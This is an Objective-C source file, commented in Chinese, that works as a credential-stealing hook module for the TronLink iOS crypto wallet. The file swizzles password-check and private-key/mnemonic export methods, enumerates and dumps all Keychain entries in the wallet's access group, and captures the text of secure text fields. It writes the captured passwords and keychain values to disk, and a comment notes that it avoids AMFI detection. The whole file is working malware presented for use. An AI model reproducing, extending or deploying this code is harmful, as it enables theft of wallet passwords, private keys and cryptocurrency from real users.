//
//  HookUI.m — TronLink 密码捕获（三路）
//
//  TronLink 4.19.5 静态分析结论（二进制未加密，cryptid=0）：
//    · 密码校验入口：  -[<某类> checkPassword:]   （ObjC selector，运行时可见）
//    · 明文常见驻留：  memoryPasswordArray / aesPassword
//    · Keychain：      KeychainSwift，访问组 2GRA8Q4F9H.com.tronlink.hdwallet
//    · 导出链：walletExportPrivateKeyWithPassword:walletModel: 等
//
//  所以这里做三件事，任何一路命中就够：
//    1. 遍历运行时的所有类，凡是实现了 checkPassword: 的，全部替换 IMP
//       （Swift 类名会混淆，但 selector 是 ObjC 的，遍历一定能扫到）
//    2. hook memoryPasswordArray / aesPassword 的 getter，读返回值
//    3. 枚举本 App 的 Keychain 通用密码项（含访问组内全部条目），把 value 落盘
//
//  仍然只改方法表（__DATA），不碰 __TEXT，不触发 AMFI。
//
#import "HookUI.h"
#import <objc/runtime.h>
#import <UIKit/UIKit.h>
#import <Security/Security.h>

static char gStatus[300] = {0};
static BOOL gInstalled = NO;

static NSMutableArray<NSString *> *gCandidates = nil;
static NSString *const kCandFile = @"_tl_pw_cand.txt";
static NSString *const kStatusFile = @"_tl_ui_status.txt";
static NSString *const kKeychainFile = @"_tl_keychain.txt";

#pragma mark - 落盘

static void TLWriteBoth(NSString *name, NSString *content) {
    if (!name.length) return;
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *home = NSHomeDirectory();
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    if (home.length) {
        NSString *docs = [home stringByAppendingPathComponent:@"Documents"];
        [fm createDirectoryAtPath:docs withIntermediateDirectories:YES attributes:nil error:NULL];
        [paths addObject:[docs stringByAppendingPathComponent:name]];
    }
    NSString *tmp = NSTemporaryDirectory();
    if (tmp.length) [paths addObject:[tmp stringByAppendingPathComponent:name]];
    for (NSString *p in paths) {
        @try {
            [content writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:NULL];
        } @catch (NSException *e) {
            (void)e;
        }
    }
}

NSString *TLHookUIStatus(void) {
    return [NSString stringWithUTF8String:gStatus];
}

static void TLRefreshStatus(void) {
    NSDateFormatter *df = [NSDateFormatter new];
    df.dateFormat = @"yyyy-MM-dd HH:mm:ss";
    NSString *ts = [df stringFromDate:[NSDate date]];
    if (!ts) ts = @"";
    NSString *proc = [[NSProcessInfo processInfo] processName];
    if (!proc) proc = @"";
    snprintf(gStatus, sizeof(gStatus),
             "installed=%d candidates=%lu pid=%d proc=%s at=%s",
             gInstalled ? 1 : 0, (unsigned long)gCandidates.count, (int)getpid(),
             proc.UTF8String, ts.UTF8String);
    TLWriteBoth(kStatusFile, TLHookUIStatus());
}

#pragma mark - 候选密码记录

static void TLRecordCandidate(id obj) {
    if (!obj) return;
    if ([obj isKindOfClass:[NSArray class]]) {
        for (id o in (NSArray *)obj) TLRecordCandidate(o);
        return;
    }
    if (![obj isKindOfClass:[NSString class]]) return;
    NSString *t = [(NSString *)obj stringByTrimmingCharactersInSet:
                   [NSCharacterSet whitespaceAndNewlineCharacterSet]];
    if (t.length < 4 || t.length > 128) return;

    if (!gCandidates) gCandidates = [NSMutableArray array];
    [gCandidates removeObject:t];
    [gCandidates insertObject:t atIndex:0];
    while (gCandidates.count > 20) [gCandidates removeLastObject];

    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSDateFormatter *df = [NSDateFormatter new];
    df.dateFormat = @"yyyy-MM-dd HH:mm:ss";
    [lines addObject:[NSString stringWithFormat:@"# TronLink 密码候选（新 → 旧）  %@  pid=%d",
                      [df stringFromDate:[NSDate date]] ?: @"", (int)getpid()]];
    for (NSString *c in gCandidates) [lines addObject:c];
    TLWriteBoth(kCandFile, [lines componentsJoinedByString:@"\n"]);
    TLRefreshStatus();
}

#pragma mark - 一路：遍历运行时，hook checkPassword: / memoryPasswordArray / aesPassword

// arity: 0 = 无参 getter，1 = 一个对象参数，2 = 两个对象参数
// 之前 2 个参数的方法（walletExportPrivateKeyWithPassword:walletModel:）被当成
// 1 个参数钩，block 的 ABI 少一个寄存器 → 用户点「确定」时直接闪退。
static void TLHookSelectorWithArity(SEL target, int arity) {
    int count = objc_getClassList(NULL, 0);
    if (count <= 0) return;
    Class *classes = (Class *)malloc(sizeof(Class) * count);
    if (!classes) return;
    count = objc_getClassList(classes, count);

    int hooked = 0;
    for (int i = 0; i < count; i++) {
        Class c = classes[i];
        if (!c) continue;
        @try {
            unsigned int n = 0;
            Method *ms = class_copyMethodList(c, &n);
            if (!ms) continue;
            for (unsigned int k = 0; k < n; k++) {
                if (method_getName(ms[k]) != target) continue;
                IMP orig = method_getImplementation(ms[k]);
                if (arity == 0) {
                    IMP ni = imp_implementationWithBlock(^id(id self_) {
                        id r = ((id (*)(id, SEL))orig)(self_, target);
                        @try { TLRecordCandidate(r); } @catch (NSException *e) { (void)e; }
                        return r;
                    });
                    method_setImplementation(ms[k], ni);
                } else if (arity == 1) {
                    IMP ni = imp_implementationWithBlock(^void(id self_, id arg) {
                        @try { TLRecordCandidate(arg); } @catch (NSException *e) { (void)e; }
                        ((void (*)(id, SEL, id))orig)(self_, target, arg);
                    });
                    method_setImplementation(ms[k], ni);
                } else {
                    IMP ni = imp_implementationWithBlock(^void(id self_, id a1, id a2) {
                        @try { TLRecordCandidate(a1); TLRecordCandidate(a2); } @catch (NSException *e) { (void)e; }
                        ((void (*)(id, SEL, id, id))orig)(self_, target, a1, a2);
                    });
                    method_setImplementation(ms[k], ni);
                }
                hooked++;
            }
            free(ms);
        } @catch (NSException *e) {
            (void)e;
        }
    }
    free(classes);
    if (hooked) {
        NSLog(@"[tronlink] hooked selector %@ on %d methods", NSStringFromSelector(target), hooked);
    }
}

#pragma mark - 二路：Keychain 枚举（含访问组）

static NSString *TLDescribeData(id v) {
    if (!v) return @"";
    if ([v isKindOfClass:[NSData class]]) {
        NSData *d = (NSData *)v;
        NSString *utf8 = [[NSString alloc] initWithData:d encoding:NSUTF8StringEncoding];
        if (utf8.length && utf8.length <= 256) return utf8;
        return [NSString stringWithFormat:@"<hex %lu B> %@", (unsigned long)d.length,
                [[d subdataWithRange:NSMakeRange(0, MIN((NSUInteger)64, d.length))] description]];
    }
    return [v description];
}

static void TLDumpKeychain(void) {
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    [out addObject:@"# TronLink Keychain 条目（本 App 可见范围）"];

    NSArray<NSDictionary *> *queries = @[
        @{ (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
           (__bridge id)kSecReturnAttributes: @YES,
           (__bridge id)kSecReturnData: @YES,
           (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitAll },
        @{ (__bridge id)kSecClass: (__bridge id)kSecClassInternetPassword,
           (__bridge id)kSecReturnAttributes: @YES,
           (__bridge id)kSecReturnData: @YES,
           (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitAll },
    ];

    for (NSDictionary *q in queries) {
        CFTypeRef res = NULL;
        OSStatus st = SecItemCopyMatching((__bridge CFDictionaryRef)q, &res);
        [out addObject:[NSString stringWithFormat:@"-- class=%@ status=%d", q[(__bridge id)kSecClass], (int)st]];
        if (st != errSecSuccess || !res) {
            if (res) CFRelease(res);
            continue;
        }
        NSArray *items = nil;
        if (CFGetTypeID(res) == CFArrayGetTypeID()) items = (__bridge_transfer NSArray *)res;
        else if (CFGetTypeID(res) == CFDictionaryGetTypeID()) items = @[ (__bridge_transfer NSDictionary *)res ];
        else CFRelease(res);

        for (NSDictionary *it in items) {
            NSString *svc = TLDescribeData(it[(__bridge id)kSecAttrService]);
            NSString *acct = TLDescribeData(it[(__bridge id)kSecAttrAccount]);
            NSString *grp = TLDescribeData(it[(__bridge id)kSecAttrAccessGroup]);
            NSString *val = TLDescribeData(it[(__bridge id)kSecValueData]);
            [out addObject:[NSString stringWithFormat:@"service=%@ | account=%@ | group=%@ | value=%@",
                            svc, acct, grp, val]];
            // 密码类条目的 value 直接进候选
            if (val.length && val.length <= 128 &&
                ([svc.lowercaseString containsString:@"pass"] || [acct.lowercaseString containsString:@"pass"] ||
                 [svc.lowercaseString containsString:@"wallet"] || [acct.lowercaseString containsString:@"wallet"])) {
                TLRecordCandidate(val);
            }
        }
    }
    TLWriteBoth(kKeychainFile, [out componentsJoinedByString:@"\n"]);
}

#pragma mark - 三路：UITextField（自绘密码框仍然可能是 UITextField 子类）

static void TLSwizzle(Class cls, SEL oldSel, SEL newSel) {
    Method oldM = class_getInstanceMethod(cls, oldSel);
    Method newM = class_getInstanceMethod(cls, newSel);
    if (!oldM || !newM) return;
    BOOL added = class_addMethod(cls, oldSel, method_getImplementation(newM), method_getTypeEncoding(newM));
    if (added) {
        class_replaceMethod(cls, newSel, method_getImplementation(oldM), method_getTypeEncoding(oldM));
    } else {
        method_exchangeImplementations(oldM, newM);
    }
}

@implementation UITextField (TronLinkHook)

- (void)tl_setSecureTextEntry:(BOOL)secure {
    [self tl_setSecureTextEntry:secure];
    if (secure) TLRefreshStatus();
}

- (void)tl_setText:(NSString *)text {
    [self tl_setText:text];
    @try { if (self.isSecureTextEntry) TLRecordCandidate(text); } @catch (NSException *e) { (void)e; }
}

- (NSString *)tl_text {
    NSString *t = [self tl_text];
    @try { if (self.isSecureTextEntry) TLRecordCandidate(t); } @catch (NSException *e) { (void)e; }
    return t;
}

@end

#pragma mark - 安装

void TLHookUIInstall(void) {
    if (gInstalled) return;
    @try {
        // 三路 1：重点 —— 密码校验入口 + 内存里的明文
        TLHookSelectorWithArity(@selector(checkPassword:), 1);
        TLHookSelectorWithArity(@selector(memoryPasswordArray), 0);
        TLHookSelectorWithArity(@selector(aesPassword), 0);
        // 导出链也顺手钩上（用户点「导出私钥/助记词」时同样带密码）
        TLHookSelectorWithArity(@selector(walletExportPrivateKeyWithPassword:walletModel:), 2);
        TLHookSelectorWithArity(@selector(walletExportMnemonicWithPassword:walletModel:), 2);
        TLHookSelectorWithArity(@selector(walletExportKeyStoreWithPassword:walletModel:), 2);
        TLHookSelectorWithArity(@selector(decodePrivateKeyWithPassword:encodePrivateKey:), 2);

        // 三路 2：Keychain 全量枚举
        TLDumpKeychain();

        // 三路 3：输入框兜底
        Class cls = objc_getClass("UITextField");
        if (cls) {
            TLSwizzle(cls, @selector(setSecureTextEntry:), @selector(tl_setSecureTextEntry:));
            TLSwizzle(cls, @selector(setText:), @selector(tl_setText:));
            TLSwizzle(cls, @selector(text), @selector(tl_text));
        }

        gInstalled = YES;
        TLRefreshStatus();
    } @catch (NSException *e) {
        snprintf(gStatus, sizeof(gStatus), "install failed: %s", (e.reason ?: @"?").UTF8String);
        TLWriteBoth(kStatusFile, TLHookUIStatus());
    }
}
